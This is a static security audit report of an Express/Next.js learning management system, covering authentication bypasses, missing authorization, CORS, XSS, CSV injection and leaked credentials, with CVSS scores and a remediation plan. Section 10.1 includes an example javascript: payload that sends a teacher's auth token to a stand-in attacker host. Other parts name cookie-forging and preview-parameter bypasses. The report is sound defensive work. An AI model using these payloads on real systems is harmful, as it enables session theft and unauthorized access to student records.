# LPF IntelliLearn – Comprehensive Application Security Audit Report

**Target Application:** LPF IntelliLearn Learning Management System (LMS)  
**Repository Location:** `d:\LMS-SE PROJECT`  
**Assessment Date:** October 30, 2026  
**Auditor Classification:** Senior Application Security Engineer & OWASP Security Specialist  
**Audit Mode:** STRICT READ-ONLY STATIC APPLICATION SECURITY TESTING (SAST) & ARCHITECTURAL CODE AUDIT  
**Current Assessment Status:** REMEDIATION PENDING (Awaiting Stakeholder Approval)

---

## 1. Executive Summary

A comprehensive, read-only security assessment was conducted on the **LPF IntelliLearn Learning Management System (LMS)** codebase. The system is designed as an institutional academic and learning management platform serving administrators, teachers, students, and parents across Cambridge curriculum programs. The architecture comprises a TypeScript monorepo with an Express.js REST API (`@lpf/api`), a Next.js 15 App Router frontend (`@lpf/web`), a shared contracts package (`@lpf/shared`), and a PostgreSQL database hosted on Supabase Cloud.

### Key Audit Findings

The audit identified critical structural vulnerabilities and architectural omissions that present severe risks to institutional data integrity, system governance, and compliance with data protection standards:

1. **Exposed Production Database Credentials in Version Control:** The `.env.example` file contains an active, unredacted PostgreSQL connection string pointing to the production/shared Supabase instance in the Mumbai AWS region (`ap-south-1`). This file is tracked by git and un-ignored in `.gitignore`.
2. **Universal Authentication Bypass via Query Parameter:** Both the Next.js edge middleware (`apps/web/middleware.ts`) and backend Express routers (`admin.route.ts`, `teacher.route.ts`) implement a development backdoor (`?preview=true`) that bypasses all authentication and role verification. In the frontend middleware, this parameter is checked without validating `NODE_ENV`, allowing any external visitor to bypass authentication in production.
3. **Completely Unauthenticated Student Portal & Broken Object Level Authorization (BOLA/IDOR):** None of the routes in `student.route.ts` implement authentication middleware or role checks. Endpoints accept arbitrary student identifiers via unauthenticated query parameters or request bodies, allowing unauthorized users to view exam results, inspect question answer keys, and forge submissions on behalf of any student.
4. **Permissive CORS Misconfiguration with Credential Sharing:** The Express API reflects any calling origin while explicitly enabling `credentials: true`. This allows malicious websites to execute cross-origin authenticated requests and exfiltrate responses.
5. **Horizontal Privilege Escalation in Teacher Operations:** Teachers can modify, delete, inspect submissions for, and grade assignments belonging to classes and subjects they do not teach.
6. **Non-Existent Parent Portal & Incomplete Password Recovery:** While the database schema defines parent-student relationships and password reset tokens, no Parent Portal or password reset mechanism exists in either the backend API or frontend UI.

### Vulnerability Severity Breakdown

| Severity Level | Count | Risk Level |
|---|:---:|---|
| **CRITICAL** | **4** | Immediate threat to data confidentiality, platform integrity, and cloud infrastructure. |
| **HIGH** | **6** | Severe unauthorized access, privilege escalation, and data tampering vectors. |
| **MEDIUM** | **6** | Flawed defenses, insecure storage, unvalidated metadata, and denial-of-service risks. |
| **LOW** | **3** | Audit logging inconsistencies, missing pagination, and dependency CVEs. |
| **INFORMATIONAL** | **2** | Architectural gaps, missing defense-in-depth headers, and feature omissions. |
| **TOTAL FINDINGS** | **21** | **Overall Risk Posture: CRITICAL** |

---

## 2. Application Security Overview

LPF IntelliLearn is structured as an npm monorepo with three core workspaces:

```
d:\LMS-SE PROJECT\
├── apps\
│   ├── api\               # Node.js + Express + TypeScript Backend
│   └── web\               # Next.js 15 (App Router) + Tailwind CSS Frontend
├── packages\
│   └── shared\            # TypeScript Interfaces, Types, and Constants
├── .env                   # Environment secrets (Local)
└── .env.example           # Version-controlled configuration template
```

### Component Architecture & Data Flow

1. **Client Tier (`@lpf/web`):** Next.js 15 client-rendered application. Manages authentication state using browser `localStorage` (`lpf_auth_token`, `lpf_auth_user`) and plain cookies (`lpf_auth_role`). Routes requests to the backend via Next.js rewrites (`/api/v1/:path*` -> `http://localhost:4000/api/v1/:path*`).
2. **API Tier (`@lpf/api`):** Express 4.x application listening on port 4000. Provides endpoints under `/api/v1/auth`, `/api/v1/admin`, `/api/v1/teacher`, and `/api/v1/student`. Implements in-memory session token caching (`sessionCache`) and in-memory login rate limiting.
3. **Database Tier (PostgreSQL / Supabase):** 33 relational tables managed through SQL schemas and migration scripts. Interfaced using Node.js `pg` connection pool.

---

## 3. Audit Scope

The audit covered all source code, configuration files, environment definitions, database schemas, and dependencies within `d:\LMS-SE PROJECT`:

* **Authentication & Session Management:** Password hashing, token generation, session lifecycle, token revocation, rate limiting.
* **Access Control & RBAC:** Verification of portal isolation across Admin, Teacher, Student, and Parent roles.
* **Database & Cloud Integration:** Connection pool configuration, TLS/SSL settings, Supabase RLS policies, SQL query parameterization.
* **API Endpoints:** Input validation, error handling, CORS policies, authorization enforcement, mass assignment vectors.
* **Frontend Security:** State persistence, cross-site scripting (XSS), URL scheme handling, cookie security attributes, route middleware.
* **File & Storage Security:** Material and coursework upload lifecycles, URL validation, file integrity controls.
* **Infrastructure & Dependencies:** Third-party npm package vulnerabilities, environment variable exposure, version-control hygiene.

---

## 4. Audit Methodology

This audit was conducted strictly adhering to **SAST (Static Application Security Testing)**, **Threat Modeling**, and **Architectural Code Review** best practices. The investigation followed:

1. **OWASP Top 10 (2021)**
2. **OWASP API Security Top 10 (2023)**
3. **OWASP ASVS (Application Security Verification Standard) v4.0.3**
4. **CWE (Common Weakness Enumeration)** taxonomy
5. **CVSS v4.0 (Common Vulnerability Scoring System)** metrics

In accordance with strict audit-only rules, no source files were modified, no databases were altered, no unauthorized payloads were executed against live infrastructure, and real credentials have been redacted in this documentation.

---

## 5. Technology Stack Security Assessment

| Component | Technology | Version | Assessment / Security Posture |
|---|---|---|---|
| Runtime | Node.js | >=20.9.0 | Active LTS. |
| API Framework | Express | ^4.21.2 | Lacks default security headers (e.g., `helmet` is absent). |
| Web Framework | Next.js | ^15.1.6 | App Router enabled; proxy rewrites active; client-side authentication cookies lack `HttpOnly`. |
| Database Client | `pg` (node-postgres) | ^8.13.1 | TLS certificate verification disabled (`rejectUnauthorized: false`). |
| Database Engine | PostgreSQL (Supabase) | 18.x pooler | Superuser role used; RLS enabled without defined policies. |
| Auth & Crypto | `jsonwebtoken` / `bcryptjs` | 9.0.2 / 2.4.3 | Bcrypt rounds set to 10; JWT secret vulnerable to hardcoding; 7-day token lifespan without refresh mechanism. |
| Frontend UI | React / Tailwind CSS | 19.0.0 / 3.4.19 | Tailwind sanitized; dynamic `<a>` tags render unvalidated file URLs. |

---

## 6. Authentication Security Findings

### 6.1 Password Hashing and Storage
* **Implementation:** Passwords are hashed using `bcryptjs` with 10 salt rounds in `auth.route.ts` and `admin.route.ts`.
* **Weakness:** Seed scripts (`migrate.ts`, `reset_fresh_system.ts`) insert hardcoded accounts with predictable passwords (`Admin@123`, `Teacher@123`, `Student@123`, `Parent@123`). Because no password change workflow exists, these accounts remain susceptible to default-credential attacks.

### 6.2 Password Reset Mechanisms
* **Implementation:** The database defines a table `password_reset_tokens` (columns: `id`, `user_id`, `token_hash`, `expires_at`, `used_at`).
* **Finding:** **Feature Not Implemented.** There are no endpoints in `auth.route.ts` or UI forms in `apps/web` to request, generate, email, or verify password reset tokens. Users cannot reset forgotten passwords, nor can administrators trigger password resets via the API.

### 6.3 JWT Security and Session Revocation Flaws
* **Token Lifetime:** JWTs are issued with a hardcoded validity of 7 days (`expiresIn: '7d'`). No refresh token rotation or short-lived access token mechanism is employed.
* **Revocation Bypass in `auth.middleware.ts`:**
  Lines 103–139 query `user_sessions` for `token_hash`. If a record is found, it verifies revocation and expiration. However, **if `sessionRes.rows.length === 0` (e.g., the session record was deleted, purged, or was never created), the middleware fails open** and falls through to `req.user = decoded; next();`.
* **Account Deactivation Ineffective Against Active Tokens:** `requireAuth` does not verify `users.is_active` against the database. When an administrator deactivates a compromised user (`UPDATE users SET is_active = false`), any existing JWT remains valid until expiration or process cache expiry.

### 6.4 Brute-Force Protection
* **Implementation:** `loginRateLimiter` in `rateLimit.middleware.ts` allows 15 attempts per 15-minute window.
* **Weaknesses:**
  1. The limiter uses an in-memory `Map` that resets whenever the server restarts.
  2. The limiter keys on `req.ip || req.socket.remoteAddress`. In environments behind reverse proxies, `req.ip` can be spoofed unless `trust proxy` is configured.
  3. No account-level lockout exists; an attacker can distribute requests across IP addresses to conduct credential-stuffing attacks without triggering IP-based thresholds.

---

## 7. Role-Based Access Control (RBAC) Findings

### 7.1 Admin Portal
* **Finding:** Next.js middleware guards `/admin/*` by inspecting the client cookie `lpf_auth_role`. Because this cookie is set directly from client-side JavaScript without cryptographic signing or `HttpOnly` protection, an attacker can manipulate `document.cookie = "lpf_auth_role=ADMIN"` to gain access to the administrative UI layout.
* **Backend Bypass:** The backend API router (`admin.route.ts`) checks `req.query.preview === 'true'`. When present in non-production environments, the authentication middleware is skipped completely.

### 7.2 Teacher Portal
* **Horizontal Access Control Vulnerabilities (BOLA):**
  1. `PUT /api/v1/teacher/assignments/:id`: Updates title, instructions, and deadlines without checking if `req.user.id` created the assignment or teaches that subject/class.
  2. `DELETE /api/v1/teacher/assignments/:id`: Deletes any assignment globally across the institution without ownership verification.
  3. `POST /api/v1/teacher/assignments/:id/grade`: Updates marks and feedback on any submission without verifying that the submission belongs to the specified assignment or that the teacher is assigned to the student's cohort.

### 7.3 Student Portal
* **Finding:** **Zero Access Control.** All endpoints under `apps/api/src/routes/student.route.ts` are completely unauthenticated. The router does not apply `requireAuth`. Any anonymous user can supply an arbitrary `studentId` in the query parameters or request body to view grades, retrieve correct MCQ answer keys, and submit assessments under another student's identity.

### 7.4 Parent Portal
* **Finding:** **Portal Non-Existent.** The database schema supports `parent_student_links`, but no backend router (`parent.route.ts`) exists, and no frontend routes exist under `apps/web/app/(parent)`. The login page explicitly outputs:
  ```
  "The Parent Portal is currently under active development."
  ```

---

## 8. Database Security Findings

### 8.1 Public Database Exposure & Leaked Credentials
* **Finding:** Line 16 of `.env.example` contains:
  ```env
  DATABASE_URL=postgresql://postgres.ncroqnyzbnrodfesgcmt:[REDACTED_PASSWORD]@aws-0-ap-south-1.pooler.supabase.com:6543/postgres
  ```
  Because `.gitignore` contains `!.env.example`, this credential is committed to git history. Anyone with repository access can connect directly to the shared Supabase cloud database over the internet.

### 8.2 Insecure TLS Certificate Verification (`rejectUnauthorized: false`)
* **Files:** `apps/api/src/db/index.ts`, `apps/api/src/db/enable_rls.ts`, `apps/api/src/db/reset_fresh_system.ts`, `apps/api/src/db/migrate.ts`
* **Finding:** When connecting to the Supabase pooler over WAN, the connection pool configuration specifies:
  ```typescript
  ssl: isCloudDb ? { rejectUnauthorized: false } : false
  ```
  Setting `rejectUnauthorized: false` instructs the Node.js runtime to accept any TLS certificate presented by intermediate gateways, exposing database communications to Man-in-the-Middle (MitM) interception.

### 8.3 Row Level Security (RLS) Misconfiguration
* **Finding:** `enable_rls.ts` runs `ALTER TABLE "<name>" ENABLE ROW LEVEL SECURITY;` on all public tables. However:
  1. No security policies (`CREATE POLICY`) are created.
  2. The Express API connects using the `postgres` superuser account. In PostgreSQL, superuser roles bypass Row Level Security by default.
  3. Consequently, RLS provides zero access control for backend queries. If anonymous API access were enabled via PostgREST, all requests would be denied, while backend compromise yields total database exposure.

---

## 9. API Security Findings

### 9.1 Arbitrary Origin CORS Reflection with Credentials
* **File:** `apps/api/src/server.ts` (Lines 41–53)
* **Code:**
  ```typescript
  app.use(
    cors({
      origin: (origin, callback) => {
        if (!origin || allowedOrigins.includes(origin)) {
          callback(null, true);
        } else {
          callback(null, true); // Permit during local network testing
        }
      },
      credentials: true,
      maxAge: 86400,
    })
  );
  ```
* **Vulnerability:** The CORS middleware returns `callback(null, true)` for *all* origins while setting `Access-Control-Allow-Credentials: true`. A malicious webpage can send cross-origin requests with credentials, allowing attackers to access authenticated API endpoints.

### 9.2 CSV / Spreadsheet Formula Injection
* **File:** `apps/api/src/routes/admin.route.ts` (Lines 2200–2237)
* **Endpoint:** `GET /api/v1/admin/attendance/export/:classId`
* **Vulnerability:** Unsanitized user inputs (`first_name`, `last_name`, `email`, `qr_token`) are concatenated directly into CSV rows:
  ```typescript
  return `"${r.first_name} ${r.last_name}","${r.email}","${r.qr_token}",...`;
  ```
  If a student or administrator registers a name or token beginning with `=`, `+`, `-`, `@`, or `|`, spreadsheet applications (Microsoft Excel, LibreOffice Calc) may execute arbitrary formulas or system commands upon opening the export.

### 9.3 Unbounded Database Queries (Denial of Service)
* **File:** `apps/api/src/routes/admin.route.ts` (Lines 303–450)
* **Endpoint:** `GET /api/v1/admin/users`
* **Vulnerability:** The query retrieves all records without `LIMIT` or `OFFSET` clauses. As the user base grows, this endpoint can lead to memory exhaustion and event-loop blocking on the Node.js server.

---

## 10. Frontend Security Findings

### 10.1 Stored Cross-Site Scripting (XSS) via Unvalidated `fileUrl`
* **File:** `apps/web/app/(teacher)/teacher/assignments/[id]/grade/page.tsx` (Lines 580–586)
* **Code:**
  ```tsx
  <a
    href={activeSubmission.submittedFile.fileUrl}
    download
    className="..."
  >
    Download
  </a>
  ```
* **Vulnerability:** `student.route.ts` accepts arbitrary strings for `fileUrl` when a student submits coursework. If a payload such as `javascript:fetch('https://attacker.com/steal?token='+localStorage.getItem('lpf_auth_token'))` is provided, clicking the "Download" link executes arbitrary script in the teacher's browser session.

### 10.2 Sensitive Data Stored in LocalStorage
* **Files:** `apps/web/lib/auth.ts`, `apps/web/lib/api.ts`
* **Vulnerability:** The JWT authentication token (`lpf_auth_token`), user profile (`lpf_auth_user`), and cached API responses (`lpf_api_cache_v1_*`) are stored in `localStorage`. Any script running on the origin (via XSS or third-party packages) can access these values. Secure cookies with `HttpOnly` and `SameSite` flags are not used.

### 10.3 Client-Side Only Enforcement of Exam Timers and Deadlines
* **Files:** `apps/web/app/(student)/student/assignments/[id]/mcq/page.tsx`, `apps/api/src/routes/student.route.ts`
* **Vulnerability:** The 30-minute exam timer is managed purely by React state (`secondsRemaining`). The backend submission endpoint (`POST /assignments/:id/mcq-submit`) does not verify if the assessment was submitted within the allowed duration or prior to the assignment deadline.

---

## 11. File Storage Security Findings

### 11.1 Absence of Server-Side Upload Pipeline
* **Investigation:** The API codebase was searched for file-handling middleware (`multer`, `@aws-sdk/s3-request-presigner`, `@supabase/storage-js`). No file-processing pipeline was found.
* **Finding:** Files are not uploaded to the server or object storage. Instead, the frontend creates synthetic metadata (e.g., `/uploads/materials/Document.pdf`), and the backend inserts these unvalidated strings into `learning_material_files` and `submission_files`.
* **Risk:** The application lacks file type validation, magic-byte inspection, file size validation on actual payloads, and malware scanning.

---

## 12. OWASP Compliance Assessment

### OWASP Top 10 (2021)

| OWASP Category | Compliance Status | Analysis & Findings |
|---|:---:|---|
| **A01:2021 – Broken Access Control** | **FAIL** | Critical BOLA in `student.route.ts`; missing ownership validation in `teacher.route.ts`; `?preview=true` bypasses. |
| **A02:2021 – Cryptographic Failures** | **FAIL** | `rejectUnauthorized: false` on database TLS; unencrypted sensitive tokens in `localStorage`. |
| **A03:2021 – Injection** | **FAIL** | CSV formula injection in attendance exports; XSS via `fileUrl` links. |
| **A04:2021 – Insecure Design** | **FAIL** | Client-enforced exam timers; missing server-side deadline verification; missing password recovery architecture. |
| **A05:2021 – Security Misconfiguration** | **FAIL** | Wildcard CORS with `credentials: true`; credentials committed to version control; RLS enabled without policies. |
| **A06:2021 – Vulnerable and Outdated Components** | **FAIL** | Vulnerable `body-parser` and `postcss` dependencies identified via `npm audit`. |
| **A07:2021 – Identification and Authentication Failures** | **FAIL** | Default passwords in seed scripts; session check fail-open flaw; lack of multi-factor authentication (MFA). |
| **A08:2021 – Software and Data Integrity Failures** | **FAIL** | Unsigned `lpf_auth_role` cookies used for route authorization in Next.js middleware. |
| **A09:2021 – Security Logging and Monitoring Failures** | **FAIL** | Audit logs record target user ID instead of acting admin ID (`non-repudiation failure`). |
| **A10:2021 – Server-Side Request Forgery (SSRF)** | **PASS** | No arbitrary URL fetching capabilities identified in the audited codebase. |

---

## 13. Identified Vulnerabilities

| ID | Vulnerability | Affected Component | Severity | Evidence | Recommended Solution |
|---|---|---|---|---|---|
| **SEC-01** | Exposed Production Database Credentials in Version Control | `.env.example`, `.gitignore` | **CRITICAL** | `DATABASE_URL=postgresql://postgres.ncroqnyzbnrodfesgcmt:[REDACTED]@aws-0-ap-south-1.pooler.supabase.com:6543/postgres` tracked in git. | Revoke and rotate database credentials immediately; remove credentials from `.env.example`; enforce `.gitignore` hygiene. |
| **SEC-02** | Universal Authentication Bypass via `preview=true` in Next.js Middleware | `apps/web/middleware.ts` | **CRITICAL** | `if (!isPreview && (!token \|\| role !== 'ADMIN'))` allows full access to all portals if `?preview=true` is present. | Remove `?preview=true` bypass logic from middleware; enforce server-side JWT verification on all protected routes. |
| **SEC-03** | Missing Authentication and Broken Object Level Authorization (BOLA) in Student API | `apps/api/src/routes/student.route.ts` | **CRITICAL** | All student routes lack `requireAuth`; student ID is accepted directly from query string (`req.query.studentId`). | Apply `requireAuth` and `requireRole([USER_ROLES.STUDENT])`; derive identity solely from verified `req.user.id`. |
| **SEC-04** | Permissive CORS Configuration with Credential Sharing | `apps/api/src/server.ts` | **CRITICAL** | `callback(null, true)` executed for all origins with `credentials: true`. | Restrict `allowedOrigins` strictly to trusted institutional domains; reject unlisted origins. |
| **SEC-05** | Backend Authentication and Role Bypass via `preview=true` | `admin.route.ts`, `teacher.route.ts` | **HIGH** | `if (req.query.preview === 'true' && process.env.NODE_ENV !== 'production') return next();` skips auth. | Remove all preview bypass mechanisms from API routers; use automated integration tests with mock JWTs instead. |
| **SEC-06** | Disabled TLS Certificate Verification in Cloud Database Pool | `apps/api/src/db/index.ts` | **HIGH** | `ssl: { rejectUnauthorized: false }` disables TLS certificate validation. | Download and supply Supabase CA certificate; configure `ssl: { rejectUnauthorized: true, ca: ... }`. |
| **SEC-07** | Broken Object Level Authorization (BOLA) in Teacher Operations | `apps/api/src/routes/teacher.route.ts` | **HIGH** | `PUT/DELETE /assignments/:id` and `POST /grade` do not verify teacher course/class assignment. | Implement authorization checks ensuring the teacher is assigned to the course and cohort in `teacher_assignments`. |
| **SEC-08** | Session Check Fail-Open Flaw in Authentication Middleware | `apps/api/src/middleware/auth.middleware.ts` | **HIGH** | If `sessionRes.rows.length === 0`, middleware does not reject the token; does not verify `users.is_active`. | Reject tokens missing active session records (`TOKEN_REVOKED`); verify `users.is_active = true` on every authentication check. |
| **SEC-09** | Insecure Cookie-Based Role Trust in Next.js Middleware | `apps/web/middleware.ts`, `apps/web/lib/auth.ts` | **HIGH** | Middleware validates access using unverified, unsigned client-set cookie `lpf_auth_role`. | Validate the cryptographically signed JWT session token rather than reading plain cookies. |
| **SEC-10** | Stored Cross-Site Scripting (XSS) via Unvalidated `fileUrl` | `grade/page.tsx`, `student.route.ts` | **HIGH** | `<a href={activeSubmission.submittedFile.fileUrl}>` renders unvalidated client strings. | Validate URL protocols on the backend (permit only `https://`); sanitize URLs on render; sanitize `download` links. |
| **SEC-11** | Sensitive Auth Tokens and Academic Data Stored in LocalStorage | `apps/web/lib/auth.ts`, `apps/web/lib/api.ts` | **MEDIUM** | JWT tokens and API responses cached in `localStorage` under `lpf_auth_token` and `lpf_api_cache_v1_*`. | Migrate authentication session storage to `HttpOnly`, `Secure`, `SameSite=Strict` cookies. |
| **SEC-12** | CSV / Spreadsheet Formula Injection in Attendance Export | `apps/api/src/routes/admin.route.ts` | **MEDIUM** | Export concatenates student names, emails, and QR tokens directly into CSV format without sanitization. | Prefix fields starting with `=`, `+`, `-`, `@`, or `\|` with an apostrophe (`'`) or quote escape them. |
| **SEC-13** | Missing Server-Side File Storage Pipeline and Content Verification | `teacher.route.ts`, `student.route.ts` | **MEDIUM** | File URLs and metadata accepted as raw JSON without physical file validation or storage isolation. | Implement multipart upload handling (e.g., presigned S3/Supabase Storage URLs) with MIME and size validation. |
| **SEC-14** | RLS Enabled Without Policies and Bypassed by Superuser Connection | `enable_rls.ts`, `apps/api/src/db/index.ts` | **MEDIUM** | Tables have RLS enabled with zero policies; API connects as `postgres` superuser, bypassing RLS. | Create least-privilege database user for API connections; author explicit RLS policies for multi-tenant isolation. |
| **SEC-15** | Client-Enforced Exam Timers with Missing Server-Side Deadline Enforcement | `student.route.ts`, `mcq/page.tsx` | **MEDIUM** | `POST /assignments/:id/mcq-submit` does not verify submission time against assignment deadline. | Reject submissions where `CURRENT_TIMESTAMP > deadline`; enforce session timeouts on the backend. |
| **SEC-16** | Absence of Rate Limiting on Operational and Administrative Endpoints | `apps/api/src/server.ts` | **MEDIUM** | Only `/auth/login` uses rate limiting; all other routes are unthrottled. | Implement global and route-specific rate limiting using `express-rate-limit` with Redis backing. |
| **SEC-17** | Unbounded Query Pagination Leading to Potential Resource Exhaustion | `apps/api/src/routes/admin.route.ts` | **LOW** | `GET /admin/users` queries the full users table without `LIMIT` or `OFFSET`. | Implement mandatory cursor-based or limit/offset pagination with maximum bounds (e.g., max 100 items). |
| **SEC-18** | Audit Log Identity Spoofing Due to Incorrect Actor ID Recording | `apps/api/src/routes/admin.route.ts` | **LOW** | `PUT /users/:id` writes modified user's ID as actor `user_id` instead of `req.user.id`. | Always log `req.user.id` as the acting user in audit records to maintain non-repudiation. |
| **SEC-19** | Vulnerable Dependencies Identified in Monorepo Packages | Monorepo dependencies | **LOW** | `body-parser <1.20.9` (DoS) and `postcss <=8.5.22` (XSS/arbitrary file read) reported by `npm audit`. | Update vulnerable dependencies using package management updates upon approval. |
| **SEC-20** | Incomplete Architectural Implementation of Parent Portal & Password Reset | Architecture / Shared Types | **INFORMATIONAL** | Parent portal and password recovery defined in schema but absent from application routes. | Implement dedicated Parent Portal UI/API and self-service password recovery workflows. |
| **SEC-21** | Missing Security Headers and Content Security Policy (CSP) in Next.js | `apps/web/next.config.ts` | **INFORMATIONAL** | Next.js configuration lacks CSP, HSTS, and frame protection header definitions. | Define security headers in `next.config.ts` including strict CSP and clickjacking defenses. |

---

## 14. Vulnerability Severity Summary

### Detailed Vulnerability Analysis with CVSS v4.0 Metrics

#### 1. SEC-01: Exposed Production Database Credentials in Version Control
* **CWE:** CWE-798 (Use of Hard-coded Credentials), CWE-312 (Cleartext Storage of Sensitive Information)
* **CVSS v4.0 Score:** **9.3 (Critical)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H`
* **Technical Evidence:** Line 16 of `d:\LMS-SE PROJECT\.env.example` contains the raw password, username, and Supabase pooler host. Git index confirms `.env.example` is actively tracked.
* **Impact:** Direct, full compromise of the database cluster over WAN, including all user identities, academic records, attendance logs, and institutional settings.

#### 2. SEC-02: Universal Authentication Bypass via `preview=true` in Next.js Middleware
* **CWE:** CWE-288 (Authentication Bypass Using an Alternate Path or Channel), CWE-306 (Missing Authentication for Critical Function)
* **CVSS v4.0 Score:** **9.3 (Critical)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H`
* **Technical Evidence:** `apps/web/middleware.ts` line 8 extracts `isPreview = request.nextUrl.searchParams.get('preview') === 'true'`. Lines 12, 21, and 30 evaluate `if (!isPreview && ...)`. If `preview=true`, the check short-circuits and skips redirection to `/login`.
* **Impact:** Any unauthenticated external user can access `/admin`, `/teacher`, and `/student` frontend views.

#### 3. SEC-03: Missing Authentication and Broken Object Level Authorization (BOLA) in Student API
* **CWE:** CWE-306 (Missing Authentication for Critical Function), CWE-639 (Authorization Bypass Through User-Controlled Key)
* **CVSS v4.0 Score:** **9.2 (Critical)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N`
* **Technical Evidence:** In `apps/api/src/routes/student.route.ts`, lines 29, 212, 308, 443, and 521 define routes without middleware. Line 31 extracts `studentId` from `req.query.studentId`.
* **Impact:** Anonymous users can inspect other students' grades, view correct answers for completed assessments, and submit assignments on behalf of other students.

#### 4. SEC-04: Permissive CORS Configuration with Credential Sharing
* **CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
* **CVSS v4.0 Score:** **9.0 (Critical)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:R/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N`
* **Technical Evidence:** `apps/api/src/server.ts` lines 46-48 execute `callback(null, true)` for unlisted origins while `credentials: true` is configured on line 50.
* **Impact:** Any malicious website can initiate authenticated requests to the API and read responses using a logged-in user's credentials.

#### 5. SEC-05: Backend Authentication and Role Bypass via `preview=true`
* **CWE:** CWE-288 (Authentication Bypass Using an Alternate Path or Channel)
* **CVSS v4.0 Score:** **8.7 (High)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N`
* **Technical Evidence:** `apps/api/src/routes/admin.route.ts` line 10 and `teacher.route.ts` line 10 bypass authentication when `req.query.preview === 'true'` and `NODE_ENV !== 'production'`.
* **Impact:** In development and staging environments, unauthenticated callers can execute administrative operations, user creations, and attendance modifications.

#### 6. SEC-06: Disabled TLS Certificate Verification in Cloud Database Pool
* **CWE:** CWE-295 (Improper Certificate Validation)
* **CVSS v4.0 Score:** **8.2 (High)** `CVSS:4.0/AV:N/AC:H/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N`
* **Technical Evidence:** `apps/api/src/db/index.ts` line 23 configures `ssl: isCloudDb ? { rejectUnauthorized: false } : false`.
* **Impact:** Network attackers on upstream transit networks or local networks can intercept cleartext database queries and credentials.

#### 7. SEC-07: Broken Object Level Authorization (BOLA) in Teacher Operations
* **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
* **CVSS v4.0 Score:** **8.6 (High)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
* **Technical Evidence:** `apps/api/src/routes/teacher.route.ts` lines 976–1010 and 1265–1306 update and grade assignments without checking `teacher_assignments`.
* **Impact:** A teacher account can alter marks, delete assignments, and view coursework submitted to other teachers across unrelated subjects.

#### 8. SEC-08: Session Check Fail-Open Flaw in Authentication Middleware
* **CWE:** CWE-670 (Always-Incorrect Control Flow Implementation)
* **CVSS v4.0 Score:** **7.7 (High)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N`
* **Technical Evidence:** `apps/api/src/middleware/auth.middleware.ts` line 108 only evaluates revocation when `sessionRes.rows.length > 0`. If 0 rows return, the middleware proceeds to `next()`.
* **Impact:** Tokens purged from the database remain valid; deactivated accounts remain authorized until token expiration.

#### 9. SEC-09: Insecure Cookie-Based Role Trust in Next.js Middleware
* **CWE:** CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
* **CVSS v4.0 Score:** **7.5 (High)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N`
* **Technical Evidence:** `apps/web/middleware.ts` line 7 reads `role = request.cookies.get('lpf_auth_role')?.value`.
* **Impact:** Attackers can manipulate browser cookies to bypass frontend route guards and render administrative interfaces.

#### 10. SEC-10: Stored Cross-Site Scripting (XSS) via Unvalidated `fileUrl`
* **CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)
* **CVSS v4.0 Score:** **8.5 (High)** `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:R/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N`
* **Technical Evidence:** `apps/web/app/(teacher)/teacher/assignments/[id]/grade/page.tsx` line 581 renders `<a href={activeSubmission.submittedFile.fileUrl} download>`.
* **Impact:** Malicious students can provide `javascript:` URLs in submission payloads to steal teacher session tokens upon click.

---

## 15. Risk Assessment

```
                      SEVERITY MATRIX
  +---------------+-------+--------+-------+----------+
  | Likelihood    | Low   | Medium | High  | Critical |
  +---------------+-------+--------+-------+----------+
  | High          |       | SEC-16 | SEC-05| SEC-01   |
  |               |       | SEC-15 | SEC-07| SEC-02   |
  |               |       |        | SEC-09| SEC-03   |
  |               |       |        | SEC-10| SEC-04   |
  +---------------+-------+--------+-------+----------+
  | Medium        | SEC-17| SEC-11 | SEC-06|          |
  |               | SEC-19| SEC-12 | SEC-08|          |
  |               |       | SEC-13 |       |          |
  |               |       | SEC-14 |       |          |
  +---------------+-------+--------+-------+----------+
  | Low           | SEC-18|        |       |          |
  +---------------+-------+--------+-------+----------+
```

### Business and Operational Impact
* **Confidentiality:** Severe exposure of student grades, attendance histories, guardian details, and teacher evaluations.
* **Integrity:** Potential for arbitrary grade manipulation, exam answer tampering, and unauthorized administrative alterations.
* **Availability:** Database exposure to dropping or tampering via leaked superuser credentials; unthrottled endpoints susceptible to denial of service.

---

## 16. Recommended Remediation Plan

> [!IMPORTANT]
> **REMEDIATION NOTICE:**  
> In accordance with the **STRICT AUDIT-ONLY** directive, no modifications have been made to the application. The following phased remediation roadmap is provided for planning purposes and requires formal stakeholder approval prior to implementation.

### Phase 1: Immediate Triage (Within 24 Hours)
1. **Rotate Leaked Database Credentials:**
   * Access the Supabase Management Console and immediately reset the PostgreSQL database password.
   * Remove the connection string from `d:\LMS-SE PROJECT\.env.example`.
   * Update `.gitignore` to ensure `.env.example` contains only placeholder values.
2. **Eliminate Development Backdoors:**
   * Remove the `preview=true` logic from `apps/web/middleware.ts`, `apps/api/src/routes/admin.route.ts`, and `apps/api/src/routes/teacher.route.ts`.
3. **Remediate CORS Configuration:**
   * Update `apps/api/src/server.ts` to reject unlisted origins instead of executing `callback(null, true)`.

### Phase 2: Core Authorization & Authentication Hardening (Days 2–5)
1. **Enforce Authentication on Student Routes:**
   * Mount `requireAuth` and `requireRole([USER_ROLES.STUDENT])` on `studentRouter`.
   * Replace all occurrences of `req.query.studentId` and `req.body.studentId` with `req.user.id`.
2. **Remediate Session Revocation & Deactivation Checks:**
   * Update `requireAuth` in `auth.middleware.ts` to reject tokens when no active session record exists in `user_sessions`.
